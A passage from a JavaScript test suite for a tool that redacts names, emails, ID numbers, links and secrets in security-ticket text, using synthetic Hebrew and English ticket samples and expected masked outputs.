    gone: ['dana', 'levi', 'omer.katz', 'katz', 'noa.bar', 'lior', 'ben-ami', 'contoso', 'vendor-mail', 'partner', 'maya', 'golan', '-hq.example', 'labs.example', 'co.il'],
    keep: ['Customer: ORG_', 'Source account: ', 'Additional recipients: ', 'Reply-To: ', 'CC: '],
    must: [/^Customer: ORG_\d+\nSource account: (USER_\d+)\nAdditional recipients: USER_\d+, USER_\d+, USER_\d+, USER_\d+\nReply-To: \1\nCC: USER_\d+$/],
    mustNot: [/@/, /ORG_\d+[-.]/],
    check: (out, rows) => {
      const org = tokOf(rows, 'contoso');
      const addrs = ['dana.levi@contoso-hq.example', 'omer.katz@contoso-hq.example', 'noa.bar@contoso-hq.example', 'lior.ben-ami@contoso-labs.example', 'maya.golan@contoso.co.il']; // allow-real-looking
      const unlinked = addrs.filter(a => !relOf(rows, a));
      if (unlinked.length) return 'not linked to the org or a person: ' + unlinked.length + ' address(es)';
      if (relOf(rows, 'lior.ben-ami@contoso-labs.example') !== org) return 'address without a person is not linked to ' + org;
      if (relOf(rows, 'partner@vendor-mail.example') === org) return 'another company\'s address is linked to the org';
      return '';
    } },
  { name: 'R1.1 the same addresses keep their tokens in the next paste of the case', pre: [EMAIL_SEED],
    input: 'Recipient: lior.ben-ami@contoso-labs.example\nFrom: dana.levi@contoso-hq.example',
    gone: ['lior', 'contoso', 'dana'], must: [/^Recipient: USER_04\nFrom: USER_01$/] },
  { name: 'R1.1 without a Customer line every address is one USER token', input: EMAIL_SEED.replace(/^Customer: Contoso\n/, ''),
    gone: ['dana', 'contoso', 'omer.katz', 'lior'], mustNot: [/@/], must: [/^Source account: (USER_\d+)\n[\s\S]*Reply-To: \1$/] },
  { name: 'R1.1 a username field equal to the local part does not break the email', input: 'User Name: dana.levi\nMail: dana.levi@contoso-hq.example',
    gone: ['dana', 'contoso'], mustNot: [/@/], must: [/^User Name: USER_\d+\nMail: USER_\d+$/] },
  // R1.2 Tab-separated field tables
  { name: 'R1.2 tab table: one person, one NAME token; labels and title stay', input: TAB_TABLE,
    gone: ['Dana', 'Zębrowska', 'Zebrowska', 'contoso-group', '11111111-2222'],
    keep: ['Display Name\t', 'Given Name\t', '\nID\tGUID_', 'Job Title\tKierownik Zmiany', '\nMail\t', '\nMobile Phone\t\nSurname\t', '\nUser Principal Name\t'],
    mustNot: [/(?:^|\n)[A-Z_]+_\d+\t/], check: tabTableCheck },
  { name: 'R1.2 tab table with a Customer line', input: 'Customer: Contoso\n' + TAB_TABLE,
    gone: ['Dana', 'Zębrowska', 'Zebrowska', 'contoso', '11111111-2222'],
    keep: ['Display Name\t', 'Job Title\tKierownik Zmiany', '\nMobile Phone\t\nSurname\t'],
    mustNot: [/(?:^|\n)[A-Z_]+_\d+\t/, /@/], check: tabTableCheck },
  { name: 'R1.2 tab table with Hebrew labels', input: 'שם תצוגה\tDana Zębrowska\nשם פרטי\tDana\nשם משפחה\tZębrowska\nתפקיד\tKierownik Zmiany\nדואר\tDana.Zebrowska@contoso-group.example',
    gone: ['Dana', 'Zębrowska', 'Zebrowska', 'contoso-group'], keep: ['שם תצוגה\t', 'שם פרטי\t', 'שם משפחה\t', 'תפקיד\tKierownik Zmiany', 'דואר\tUSER_'],
    check: out => { const n = out.match(/^שם תצוגה\t(NAME_\d+)\nשם פרטי\t(NAME_\d+)\nשם משפחה\t(NAME_\d+)\n/); return n && n[1] === n[2] && n[1] === n[3] ? '' : 'display, given and surname are not one NAME token'; } },
  { name: 'R1.2 tab table with Hebrew labels and Hebrew values', input: 'שם תצוגה\tדנה לוי\nשם פרטי\tדנה\nשם משפחה\tלוי',
    gone: ['דנה', 'לוי'], keep: ['שם תצוגה\t', 'שם פרטי\t', 'שם משפחה\t'],
    check: out => { const n = out.match(/^שם תצוגה\t(NAME_\d+)\nשם פרטי\t(NAME_\d+)\nשם משפחה\t(NAME_\d+)$/); return n && n[1] === n[2] && n[1] === n[3] ? '' : 'display, given and surname are not one NAME token'; } },
  { name: 'R1.2 the same table written with colons', input: 'Display Name: Dana Zębrowska\nGiven Name: Dana\nSurname: Zębrowska',
    gone: ['Dana', 'Zębrowska'],
    check: out => { const n = out.match(/^Display Name: (NAME_\d+)\nGiven Name: (NAME_\d+)\nSurname: (NAME_\d+)$/); return n && n[1] === n[2] && n[1] === n[3] ? '' : 'display, given and surname are not one NAME token'; } },
  { name: 'R1.2 a two-column table is not read as a CSV header', input: 'Display Name\tOmer Katz\nSurname\tKatz\nJob Title\tShift Lead\nMobile Phone\t',
    gone: ['Omer', 'Katz'], keep: ['Surname\t', 'Job Title\t', 'Mobile Phone\t'], mustNot: [/(?:^|\n)[A-Z_]+_\d+\t/] },
  // R1.3 "Org - First Last" with an organization not in capitals
  orgLinesCase('R1.3 Org - First Last, org in mixed case, with a Customer line', 'Contoso', true),
  orgLinesCase('R1.3 Org - First Last, two-word org', 'Contoso Group', true),
  orgLinesCase('R1.3 Org - First Last, org in capitals', 'CUSTCO', true),
  orgLinesCase('R1.3 Org - First Last, mixed case, no Customer line: the shape vouches', 'Contoso', false),
  { name: 'R1.3 a site in parentheses after a mixed-case org', input: 'Requester\nContoso - Dana Levi (Contoso-Harbor)\nAssignee*',
    gone: ['Dana', 'Levi', 'Contoso', 'Harbor'], must: [/^Requester\n(ORG_\d+) - NAME_\d+ \(\1-GEO_\d+\)\nAssignee\*$/] },
  { name: 'R1.3 lines with no person shape stay', exact: true,
    input: 'Data Center - North Wing\nTo: Security Team - Weekly Report\nRelease Notes - Version Two\nAzure Portal - Sign In' },
  // R1.4 The ticket header bar
  { name: 'R1.4 header bar: doubled org and a name glued to the status', input: HEADER_BAR, roundTrip: true,
    gone: ['Contoso', 'Dana', 'Levi'], keep: ['Pending Incident #123456', '_IntegrationPending Incident #123457'],
    must: [/^Requester\n(ORG_\d+) - (NAME_\d+)\n\1\1 - \2Pending Incident #123456\n\1\1_IntegrationPending Incident #123457$/] },
  { name: 'R1.4 header bar with a two-word org', input: HEADER_BAR.replace(/Contoso/g, 'Contoso Group'), roundTrip: true,
    gone: ['Contoso', 'Dana', 'Levi'], must: [/^Requester\n(ORG_\d+) - (NAME_\d+)\n\1\1 - \2Pending Incident #123456\n\1\1_IntegrationPending Incident #123457$/] },
  { name: 'R1.4 header bar alone, other status words', roundTrip: true,
    input: 'ContosoContoso - Dana LeviSolved Incident #123458\nContosoContoso - Dana LeviOn-hold Incident #123459\nContosoContoso - Omer KatzOpen Incident #123460',
    gone: ['Contoso', 'Dana', 'Levi', 'Omer Katz', 'Katz'], keep: ['Solved Incident #123458', 'On-hold Incident #123459', 'Open Incident #123460'],
    must: [/^(ORG_\d+)\1 - (NAME_\d+)Solved Incident #123458\n\1\1 - \2On-hold Incident #123459\n\1\1 - NAME_\d+Open Incident #123460$/] },
  { name: 'R1.4 header bar when a user table also names the person',
    input: 'Customer: Contoso\nRequester\nContoso - Dana Levi\nContosoContoso - Dana LeviPending Incident #123456\nDisplay Name\tDana Levi\nGiven Name\tDana\nSurname\tLevi\nMail\tdana.levi@contoso-hq.example',
    gone: ['Contoso', 'Dana', 'Levi'], keep: ['Pending Incident #123456'],
    must: [/^Customer: (ORG_\d+)\nRequester\n\1 - (NAME_\d+)\n\1\1 - \2Pending Incident #123456\nDisplay Name\t\2\nGiven Name\t\2\nSurname\t\2\nMail\tUSER_\d+$/] },
  // R1.5 The Related alerts panel
  { name: 'R1.5 Related alerts: a name before " · NAI" or " · attached to"', input: RELATED,
    gone: ['Omer Katz', 'Katz', 'Yoni', 'Kaplan', 'ACME'],
    keep: ['Related alerts\n#123458\nSuspicious Process Creation\n', ' · NAI · same hash: 9f86d081884c7d659a2feaa0c55ad015 · only in a comment', '#123459\nWildFire Malware\n', '#123460\nMalicious email detected\n', ' · attached to #123461 (sent to the customer, waiting) · same hash: '],
    must: [/^ORG_\d+ MDR - SOC - (NAME_\d+)\n[\s\S]*\n\1 · NAI ·[\s\S]*\n(NAME_\d+) · NAI ·[\s\S]*\n\2 · attached to #123461/] },
  { name: 'R1.5 a line that is not a person before " · TP" stays', exact: true,
    input: 'Process Creation · TP · closed by rule\nSuspicious Activity · FP · tuned' },
  // R1.6 A site name in an AD group path
  { name: 'R1.6 AD group path: the site after the org becomes GEO', input: 'Customer: Contoso\nUser AD group: People > Contoso Harbor Park > Contoso',
    gone: ['Contoso', 'Harbor', 'Park'], keep: ['User AD group: People > '], must: [/^Customer: (ORG_\d+)\nUser AD group: People > \1 GEO_\d+ > \1$/] },
  { name: 'R1.6 AD group path with the org on the Watch List', terms: 'Contoso = ORG', input: 'User AD group: People > Contoso Harbor Park > Contoso',
    gone: ['Contoso', 'Harbor', 'Park'], must: [/^User AD group: People > (ORG_\d+) GEO_\d+ > \1$/] },
  { name: 'R1.6 a group name after the org is not a site', input: 'Customer: Contoso\nUser AD group: People > Contoso Users > Contoso',
    gone: ['Contoso'], must: [/^Customer: (ORG_\d+)\nUser AD group: People > \1 Users > \1$/] },
  // Found by the independent review before shipping 1.13.11: shapes near the new rules that must not change.
  { name: 'review: team-code lines that are not agent labels stay', exact: true,
    input: 'Contoso - CTI - Cobalt Strike\nCobalt Strike beacon seen on 3 hosts. Strike count rose.\nContoso - SOC - Shift Handover\nthe shift handover note: next shift starts at 08:00.\nWeekly Report - SOC - Shift Handover\nFabrikam - DFIR - Lateral Movement' },
  { name: 'review: To/From lines with a team or a bot after a mixed-case org stay', exact: true,
    input: 'From: Contoso - Payroll Notifications\nTo: Contoso - Shift Leads\nCc: Fabrikam - Cyber Defense\nFrom: Zoom - Missed Call\nTo: Contoso - Payroll Bot\nRequester\nContoso - Payroll Bot\nContoso - Cobalt Strike, Contoso - Brute Force\nFrom: Contoso - Microsoft Defender\nTo: Contoso - Cortex XDR' },
  { name: 'review: the Related alerts shape outside the panel stays', exact: true,
    input: 'Summary\nBrute Force · TP · closed\nbrute force attempts seen; force reset done.\nCobalt Strike · Malicious\nModel Breach · NAI' },
  { name: 'review: a display name that is not a person is not split into words',
    input: 'Display Name: Backup Service\nUser Name: svc_bkp\nthe backup job failed; backup retried.\n\nDisplay Name\tConference Room\nMail\troom1@contoso.example\n\nwe had a conference call; the room was booked.\n\nDisplay Name\tBreak Glass\nUser Name\tbreakglass01\n\nGlass was broken.',
    keep: ['the backup job failed; backup retried.', 'we had a conference call; the room was booked.', 'Glass was broken.'] },
  { name: 'review: a Hebrew display name without name rows is not split into words',
    input: 'שם תצוגה: מנהל מערכת\nהמערכת דיווחה על מנהל חדש.\nשם תצוגה\tשירות גיבוי\nשירות הגיבוי נכשל.', keep: ['המערכת דיווחה על מנהל חדש.', 'שירות הגיבוי נכשל.'] },
  { name: 'review: group names after the org are not sites',
    input: 'Customer: Contoso\nUser AD group: People > Contoso Backup Operators > Contoso\nUser AD group: People > Contoso Remote Desktop Users > Contoso\nUser AD group: People > Contoso MFA Exempt > Contoso\nUser AD group: People > Contoso License E5 > Contoso\nUser AD group: People > Contoso Payroll > Contoso\npayroll runs monthly.',
    keep: [' Backup Operators > ', ' Remote Desktop Users > ', ' MFA Exempt > ', ' License E5 > ', ' Payroll > ', 'payroll runs monthly.'], mustNot: [/GEO_\d+/] },
  { name: 'review: two people sharing a first name do not share its token',
    input: 'Display Name\tDana Levi\nGiven Name\tDana\nSurname\tLevi\n\nDisplay Name\tDana Katz\nGiven Name\tDana\nSurname\tKatz',
    gone: ['Dana', 'Levi', 'Katz'],
    check: out => { const m = out.match(/^Display Name\t(NAME_\d+)\nGiven Name\t(NAME_\d+)\nSurname\t(NAME_\d+)\n\nDisplay Name\t(NAME_\d+)\nGiven Name\t(NAME_\d+)\nSurname\t(NAME_\d+)$/);
      if (!m) return 'unexpected shape'; if (m[1] === m[4]) return 'two people, one token';
      if (m[3] !== m[1] || m[6] !== m[4]) return 'a surname lost its person'; if (m[2] === m[1] || m[2] === m[4] || m[5] !== m[2]) return 'the shared first name took one person\'s token'; return ''; } },
  { name: 'review: name rows with bidi marks are one token',
    input: 'שם תצוגה\t‏דנה לוי‏\nשם פרטי\tדנה\nשם משפחה\tלוי', gone: ['דנה', 'לוי'],
    check: out => { const n = out.match(/^שם תצוגה\t(NAME_\d+)\nשם פרטי\t(NAME_\d+)\nשם משפחה\t(NAME_\d+)$/); return n && n[1] === n[2] && n[1] === n[3] ? '' : 'not one NAME token'; } },
  { name: 'review: with only Given and Surname rows, the full name in the text is one token',
    input: 'Given Name\tTzipora\nSurname\tAbergil\n\nTzipora Abergil signed in.', gone: ['Tzipora', 'Abergil'], must: [/\n\n(NAME_\d+) signed in\.$/], mustNot: [/NAME_\d+ NAME_\d+/] },
  { name: 'review: header bar with an all-caps surname, and with no spaces around the dash',
    input: 'ContosoContoso - Tzipora ABERGILPending Incident #123456\nContosoContoso-Tzipora AbergilPending Incident #123457',
    gone: ['Contoso', 'Tzipora', 'Abergil'], must: [/^(ORG_\d+)\1 - NAME_\d+Pending Incident #123456\n\1\1-NAME_\d+Pending Incident #123457$/] },
  { name: 'review: an org known as a word prefix of the Customer line vouches too',
    input: 'Customer: Contoso Group\nRequester\nContoso - Tzipora Abergil\n\nCustomer: Fabrikam\nFabrikam Group - Yoni Kaplan', gone: ['Tzipora', 'Abergil', 'Yoni', 'Kaplan'] },
  { name: 'review: an agent label with MDR and a first name not in the list',
    input: 'Fabrikam MDR - SOC - Tzipora Abergil', gone: ['Tzipora', 'Abergil', 'Fabrikam'], keep: [' MDR - SOC - '] },
];

// Release R2 (1.13.12, 6 Nov 2026): false positives, links on public services and reference ids (docs/ROADMAP.md R2).
// All values are synthetic. Israeli ID numbers are generated here: ID_OK pass the checksum, ID_BAD fail it.
// Extra fields on top of the Runner ones: `opts` = checkbox overrides; `queue` = the numbers the review
// queue must offer as "kept as written" (sorted), [] for none; `persistOff` = consistent tokens off.
const idChecksumOk = s => { const id = s.padStart(9, '0'); if (/^(\d)\1{8}$/.test(id)) return false; let sum = 0;
  for (let i = 0; i < 9; i++) { let n = +id[i] * ((i % 2) + 1); if (n > 9) n -= 9; sum += n; } return sum % 10 === 0; };
const ID_OK = [], ID_BAD = [];
for (let n = 210000000; ID_OK.length < 40 || ID_BAD.length < 4; n += 137) (idChecksumOk(String(n)) ? ID_OK : ID_BAD).push(String(n));
const sorted = a => [...a].sort();
const FORMS_ID = '1FAIpQLSdZq3vXk9Lm2Pn8Rt5Wy7Ab4Cd6Ef8Gh0Jk2Lm4Np6Qr8StUv';
const FORMS = 'https://docs.google.com/forms/d/e/' + FORMS_ID + '/viewform?usp=publish-editor';
const FORMS_DASH = 'https://docs.google.com/forms/d/e/1FAIpQLSe-sql-01Xy7_Ab12-abcd1234-Kq9Lm2Pn8Rt5Wy7Ab4Cd6/viewform';
const XSIAM = 'Cortex XSIAM · Malware · Incident #241000\nOpen investigation #241000 ↗\ncontoso.xdr.example/incident-view?caseId=241000\nIncident Id\n241000\nCortex XSIAM · Credential Access · Incident #30871000\nOpen investigation #30871000-caseinfo ↗\nParent XDR Incident: INCIDENT-239000\n- Ticket ID = SCTASK0012345\n- URL = https://contoso.service-now.example/sc_task.do?sys_id=0123456789abcdef0123456789abcdef';
const XSIAM_OUT = 'Cortex XSIAM · Malware · Incident #ID_REF_01\nOpen investigation #ID_REF_01 ↗\ncontoso.xdr.example/incident-view?caseId=ID_REF_01\nIncident Id\nID_REF_01\nCortex XSIAM · Credential Access · Incident #ID_REF_02\nOpen investigation #ID_REF_02-caseinfo ↗\nParent XDR Incident: INCIDENT-ID_REF_03\n- Ticket ID = ID_REF_04\n- URL = https://contoso.service-now.example/sc_task.do?sys_id=GUID_01';
const oneWaySsn = (rows, n) => { const r = rows.find(x => x.key === n); return r && /^SSN_\d+$/.test(r.token) ? '' : n + ' is not an SSN token (' + (r ? r.token : 'not masked') + ')'; };
const R2 = [
  // R2.1 Israeli ID numbers: masked only next to an ID label (decision 2)
  { name: 'R2.1 alert title: a number passing the ID check stays, offered once in review', exact: true,
    input: 'Ticket: | In-process shellcode Protection - ' + ID_OK[0] + '\nSubject: In-process shellcode Protection - ' + ID_OK[0], queue: [ID_OK[0]] },
  { name: 'R2.1 internal_id column: every number stays, the passing ones are offered once', exact: true,
    input: 'internal_id\tissue_name\tdate\n' + ID_OK[0] + '\tShellcode\t2026-11-01\n' + ID_BAD[0] + '\tShellcode\t2026-11-01\n' + ID_OK[1] + '\tInjection\t2026-11-02\n' + ID_BAD[1] + '\tInjection\t2026-11-02\n' + ID_OK[0] + '\tShellcode\t2026-11-03',
    queue: sorted([ID_OK[0], ID_OK[1]]) },
  { name: 'R2.1 next to an ID label: SSN, one-way, not in the review queue',
    input: ['ת"ז: ' + ID_OK[0], 'ת.ז. ' + ID_OK[1], 'תעודת זהות ' + ID_OK[2], 'מספר זהות: ' + ID_OK[3], 'ID number: ' + ID_OK[4], 'Israeli ID ' + ID_OK[5], 'National ID: ' + ID_OK[6], 'Teudat Zehut ' + ID_OK[7], 'ת.ז\t' + ID_OK[8]].join('\n'),
    gone: ID_OK.slice(0, 9), queue: [],
    must: [/^ת"ז: SSN_\d+\nת\.ז\. SSN_\d+\nתעודת זהות SSN_\d+\nמספר זהות: SSN_\d+\nID number: SSN_\d+\nIsraeli ID SSN_\d+\nNational ID: SSN_\d+\nTeudat Zehut SSN_\d+\nת\.ז\tSSN_\d+$/],
    check: (out, rows) => ID_OK.slice(0, 9).map(n => oneWaySsn(rows, n)).filter(Boolean).join('; ') },
  { name: 'R2.1 other spellings of the label: gershayim, מס\' זהות, the label on its own line, JSON keys',
    input: 'ת״ז ' + ID_OK[0] + '\nמס\' זהות: ' + ID_OK[1] + '\nIsraeli ID:\n' + ID_OK[2] + '\nת"ז\n' + ID_OK[3] + '\n{"national_id":"' + ID_OK[4] + '","teudat_zehut": "' + ID_OK[5] + '","israeliId":' + ID_OK[6] + '}\nID No. ' + ID_OK[7],
    gone: ID_OK.slice(0, 8), queue: [], check: (out, rows) => ID_OK.slice(0, 8).map(n => oneWaySsn(rows, n)).filter(Boolean).join('; ') },
  { name: 'R2.1 a bare ID or User ID label is not an ID label', exact: true,
    input: 'ID: ' + ID_OK[0] + '\nUser ID: ' + ID_OK[1] + '\nid ' + ID_OK[2] + '\nTicket ID number: ' + ID_OK[3] + '\nEmployee ID number ' + ID_OK[4] + '\nuser_id_number=' + ID_OK[5],
    queue: sorted(ID_OK.slice(0, 6)) },
  { name: 'R2.1 review: more label spellings and separators', 
    input: ['תז: ' + ID_OK[10], "ת''ז: " + ID_OK[11], "מס' ת''ז " + ID_OK[12], "ת.ז. מס' " + ID_OK[13], 'תעודת-זהות: ' + ID_OK[14], 'TZ: ' + ID_OK[15], 'T.Z. ' + ID_OK[16],
      'Identity number: ' + ID_OK[17], 'ID card: ' + ID_OK[18], 'Personal identification number: ' + ID_OK[19], 'The caller gave ID number ' + ID_OK[20], 'Customer ID number: ' + ID_OK[21],
      'Teudat Zehut,' + ID_OK[22], '| ID number | ' + ID_OK[23] + ' |', '<IdNumber>' + ID_OK[24] + '</IdNumber>', 'national_id;' + ID_OK[25], 'ID number:\u00A0' + ID_OK[26], 'ת"ז:\u200F' + ID_OK[27],
      'Israeli ID:\n\n' + ID_OK[28], 'ID number:' + ' '.repeat(50) + ID_OK[29], '{"tz":"' + ID_OK[30] + '","identity_number":"' + ID_OK[31] + '"}', 'ת.ז.' + ID_OK[32], 'His ID number: ' + ID_OK[33] + '.'].join('\n'),
    gone: ID_OK.slice(10, 34), queue: [] },
  { name: 'R2.1 review: a list after a label, and a table column whose header is a label',
    input: 'ת"ז: ' + ID_OK[0] + ', ' + ID_OK[1] + '\nID numbers: ' + ID_OK[2] + ' and ' + ID_OK[3] + '\nname,teudat_zehut,phone\nDana Levi,' + ID_OK[4] + ',050-0000000\nOmer Katz,' + ID_OK[5] + ',050-0000001\n\nשם\tת.ז\tטלפון\nדנה\t' + ID_OK[6] + '\t050-0000002\n| Name | ID number |\n|---|---|\n| Noa | ' + ID_OK[7] + ' |',
    gone: ID_OK.slice(0, 8), queue: [] },
  { name: 'R2.1 review: the label is read from the whole paste, also with consistent tokens off', persistOff: true,
    input: 'Protection - ' + ID_OK[0] + '\nUser Name: jdoe99\nID number: ' + ID_OK[0], gone: [ID_OK[0], 'jdoe99'], queue: [] },
  { name: 'R2.1 review: record numbers and words that are not ID labels stay', exact: true,
    input: 'Session ID number: ' + ID_OK[0] + '\nProcess ID No ' + ID_OK[1] + '\nOrder ID: ' + ID_OK[2] + '\nתזכורת ' + ID_OK[3] + '\ntz offset 120',
    queue: sorted(ID_OK.slice(0, 4)) },
  { name: 'R2.1 the same number labelled once is masked everywhere, and leaves the queue',
    input: 'ID number: ' + ID_OK[0] + '\nTicket: | In-process shellcode Protection - ' + ID_OK[0], gone: [ID_OK[0]], queue: [],
    must: [/^ID number: (SSN_\d+)\nTicket: \| In-process shellcode Protection - \1$/] },
  { name: 'R2.1 a label glued inside a longer word is not an ID label; idNumber and NationalID are', 
    input: 'ProcessIdNumber: ' + ID_OK[0] + '\ninternationalId: ' + ID_OK[1] + '\nidNumber: ' + ID_OK[2] + '\nNationalID ' + ID_OK[3],
    keep: ['ProcessIdNumber: ' + ID_OK[0], 'internationalId: ' + ID_OK[1]], gone: [ID_OK[2], ID_OK[3]], queue: sorted([ID_OK[0], ID_OK[1]]) },
  { name: 'R2.1 a number that fails the check is never offered', exact: true,
    input: 'Ticket: | In-process shellcode Protection - ' + ID_BAD[0] + '\ninternal_id ' + ID_BAD[1], queue: [] },
  { name: 'R2.1 US SSN without a label is still masked', input: 'SSN 123-45-6789 and 123-45-6789 on file', gone: ['123-45-6789'], must: [/^SSN (SSN_\d+) and \1 on file$/] },
  // R2.2 Links on public services stay whole (decision 3)
  { name: 'R2.2 Google Forms link stays byte for byte', exact: true, input: 'Clicked URL: ' + FORMS },
  { name: 'R2.2 the same link inside an a href', exact: true, input: '<a href="' + FORMS + '">' + FORMS + '</a>' },
  { name: 'R2.2 the link followed by a word joiner (U+2060), as the ticket page copies it', exact: true, input: 'URL to block: ' + FORMS + '⁠\nBlock it in the proxy.' },
  { name: 'R2.2 the link without its query string, and as link text without a scheme', exact: true,
    input: 'https://docs.google.com/forms/d/e/' + FORMS_ID + '/viewform\ndocs.google.com/forms/d/e/' + FORMS_ID + '/viewform' },
  { name: 'R2.2 a public link whose id holds host-like pieces stays whole', exact: true, input: 'Clicked URL: ' + FORMS_DASH },
  { name: 'R2.2 the link stays whole inside a ticket that is otherwise masked',
    input: 'Customer: Contoso\nUser Name: jdoe99\nClicked URL: ' + FORMS + '\nThe user jdoe99 clicked the link.',
    gone: ['Contoso', 'jdoe99'], keep: ['Clicked URL: ' + FORMS + '\n'] },
  { name: 'R2.2 public link: a secret in the query string is still masked',
    input: 'https://contoso.blob.core.windows.net/backups/db.bak?sv=2022-11-02&sig=Xq9vL2mN8pR4tW6yZ1bC3dF5gH7jK0aS2eU4iO6uY8%3D&se=2026-11-07',
    gone: ['Xq9vL2mN8pR4tW6yZ1bC3dF5gH7jK0aS2eU4iO6uY8'], keep: ['/backups/db.bak?sv=2022-11-02&sig=', '&se=2026-11-07'] },
  { name: 'R2.2 public link: an email in the query string and a known user in the path are still masked',
    input: 'User Name: jdoe99\nhttps://login.microsoftonline.com/common/oauth2/authorize?login_hint=dana.levi@contoso-hq.example\nhttps://github.com/jdoe99/tools/blob/main/run.ps1',
    gone: ['dana.levi', 'contoso-hq', 'jdoe99'], keep: ['https://login.microsoftonline.com/common/oauth2/authorize?login_hint=USER_', 'https://github.com/USER_', '/tools/blob/main/run.ps1'] },
  { name: 'R2.2 public link: a tenant GUID in the path is still masked',
    input: 'https://login.microsoftonline.com/11111111-2222-4333-8444-555555555555/oauth2/v2.0/token',
    gone: ['11111111-2222'], must: [/^https:\/\/login\.microsoftonline\.com\/GUID_01\/oauth2\/v2\.0\/token$/] },
  { name: 'R2.2 a link on the customer\'s own storage account keeps its path rules',
    input: 'https://abcd0123.blob.core.windows.net/backup-sql-01/db.bak', gone: ['abcd0123', 'backup-sql-01'], keep: ['.blob.core.windows.net/', '/db.bak'] },
  { name: 'R2.2 review: the link ends at the field separator of a log line',
    input: '2026-11-01,https://docs.google.com/forms/d/e/' + FORMS_ID + '/viewform,DESKTOP-4F1KQ9A,NYC-DT-0234\nurl=https://www.google.com/search|dest=NYC-DT-0235|src=DESKTOP-4F1KQ9B\nsee (https://github.com/contoso/app),DESKTOP-4F1KQ9C\nvia github.com/contoso/app;host=DESKTOP-4F1KQ9D;key=Zk9Xq2LmW8pR4tY6zB1cN3vF5gH7jD0aSq\nurl,api_key\nhttps://github.com/contoso/app,Zk9Xq2LmW8pR4tY6zB1cN3vF5gH7jD0aSr',
    gone: ['DESKTOP-4F1KQ9A', 'NYC-DT-0234', 'NYC-DT-0235', 'DESKTOP-4F1KQ9B', 'DESKTOP-4F1KQ9C', 'DESKTOP-4F1KQ9D', 'Zk9Xq2LmW8pR4tY6zB1cN3vF5gH7jD0aSq', 'Zk9Xq2LmW8pR4tY6zB1cN3vF5gH7jD0aSr'],
    keep: ['2026-11-01,https://docs.google.com/forms/d/e/' + FORMS_ID + '/viewform,', 'url=https://www.google.com/search|dest=', 'see (https://github.com/contoso/app),', 'via github.com/contoso/app;host='] },
  { name: 'R2.2 review: webhook tokens are masked in every spelling',
    input: 'https://ptb.discord.com/api/webhooks/1234567890123456789/Xy9_Kq2Lm8Np4Rt6Vw1Za3Bc5De7Fg9Hj0Kl2Mn4Pq6Rs8Tu0Vw2Xy4Za6Bc8De0Fg2\nhttp://discord.com/api/v10/webhooks/1234567890123456789/Ab9_Kq2Lm8Np4Rt6Vw1Za3Bc5De7Fg9Hj0Kl2Mn4Pq6Rs8Tu0Vw2Xy4Za6Bc8De0Fg2\ndiscordapp.com/api/webhooks/1234567890123456789/Cd9_Kq2Lm8Np4Rt6Vw1Za3Bc5De7Fg9Hj0Kl2Mn4Pq6Rs8Tu0Vw2Xy4Za6Bc8De0Fg2\nhttps://hooks.slack.com/triggers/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\nhooks.slack.com/workflows/T0A1B2C3D/A0B1C2D3E4F/123456789012345678/Ab3dE5fG7hI9jK1lM3nO5pQ7',
    gone: ['Xy9_Kq2Lm8', 'Ab9_Kq2Lm8', 'Cd9_Kq2Lm8', '9f8e7d6c5b4a39281706f5e4d3c2b1a0', 'Ab3dE5fG7hI9jK1lM3nO5pQ7', 'T0A1B2C3D'], keep: ['discord.com/api/webhooks/', 'discord.com/api/v10/webhooks/', 'hooks.slack.com/triggers/', 'hooks.slack.com/workflows/'] },
  { name: 'R2.2 review: customer resources on public suffixes keep their rules',
    input: 'https://contoso-func.azurewebsites.net/api/orders/9f2bK7xQ1mL4pR8tW3yZ6cV0nB5hJ2dFq3Lw8Zx0Yt6Rv\nhttp://payments-api.prod.svc.cluster.local:8080/v1/charge/8f2bK7xQ1mL4pR8tW3yZ6cV0nB5hJ2dF\nhttps://contoso-prod.s3.amazonaws.com/backups/7f2bK7xQ1mL4pR8tW3yZ6cV0nB5hJ2dF/db.sql\nhttps://s3.amazonaws.com/backup-sql-01/db.bak\nhttps://contoso.sharepoint.com/:x:/g/personal/dana_levi_contoso_com/EaB3dE5fG7hI9jK1lM3nO5pQ7rS9tU1vW3xY5zA7bC9dE1fG?e=Xk9Lm2\nhttps://www.google.com/amp/s/reset.contoso-hq.example/t/6fK2mQ7xL4vB8nR1sT6wY3zA5cE0',
    gone: ['9f2bK7xQ1mL4pR8tW3yZ6cV0nB5hJ2dF', '8f2bK7xQ1mL4pR8tW3yZ6cV0nB5hJ2dF', '7f2bK7xQ1mL4pR8tW3yZ6cV0nB5hJ2dF', 'backup-sql-01', 'EaB3dE5fG7hI9jK1lM3nO5pQ7rS9tU1vW3xY5zA7bC9dE1fG', '6fK2mQ7xL4vB8nR1sT6wY3zA5cE0'] },
  { name: 'R2.2 review: a OneDrive personal path keeps the user\'s UPN masked',
    input: 'https://contoso-my.sharepoint.com/:x:/g/personal/dana_levi_contoso_com/EaB3cD5eF7gH9iJ1kL3mN5oP7qR9sT1uV3wX5yZ7aB9cD?e=Xk9Lm2',
    gone: ['dana_levi', 'EaB3cD5eF7gH9iJ1kL3mN5oP7qR9sT1uV3wX5yZ7aB9cD'], keep: ['?e=Xk9Lm2'] },
  { name: 'R2.2 review: a Defender device link: the machine id is a GUID token',
    input: 'https://security.microsoft.com/machines/v2/0123456789abcdef0123456789abcdef01234567/overview\nsecurity.microsoft.com/machines/0123456789abcdef0123456789abcdef01234567/timeline',
    gone: ['0123456789abcdef0123456789abcdef01234567'], must: [/^https:\/\/security\.microsoft\.com\/machines\/v2\/(GUID_\d+)\/overview\nsecurity\.microsoft\.com\/machines\/\1\/timeline$/] },
  { name: 'R2.2 review: in another link a name in the path is not shown by the split',
    input: 'https://reset.contoso-hq.example/u/jdoe99/t/9fK2mQ7xL4vB8nR1sT6wY3zA5cE0\nhttps://invite.contoso-hq.example/invite/dana.levi/8fK2mQ7xL4vB8nR1sT6wY3zA5cE0/accept\nhttps://files.contoso-hq.example/share/7fK2mQ7xL4vB8nR1sT6wY3zA5cE0/x7Q2',
    gone: ['jdoe99', 'levi', '9fK2mQ7x', '8fK2mQ7x', '7fK2mQ7x'], keep: ['reset.contoso-hq.example/', 'invite.contoso-hq.example/', 'files.contoso-hq.example/'] },
  { name: 'R2.2 other link: a random id in the path is one token, not the whole path',
    input: 'https://files.contoso-hq.example/share/1aB2cD3eF4gH5iJ6kL7mN8oP9qR/download?dl=1',
    gone: ['1aB2cD3eF4gH5iJ6kL7mN8oP9qR'], must: [/^https:\/\/files\.contoso-hq\.example\/share\/SECRET_01\/download\?dl=1$/] },
  // R2.3 "account takeover."
  { name: 'R2.3 security words after "account" stay', exact: true,
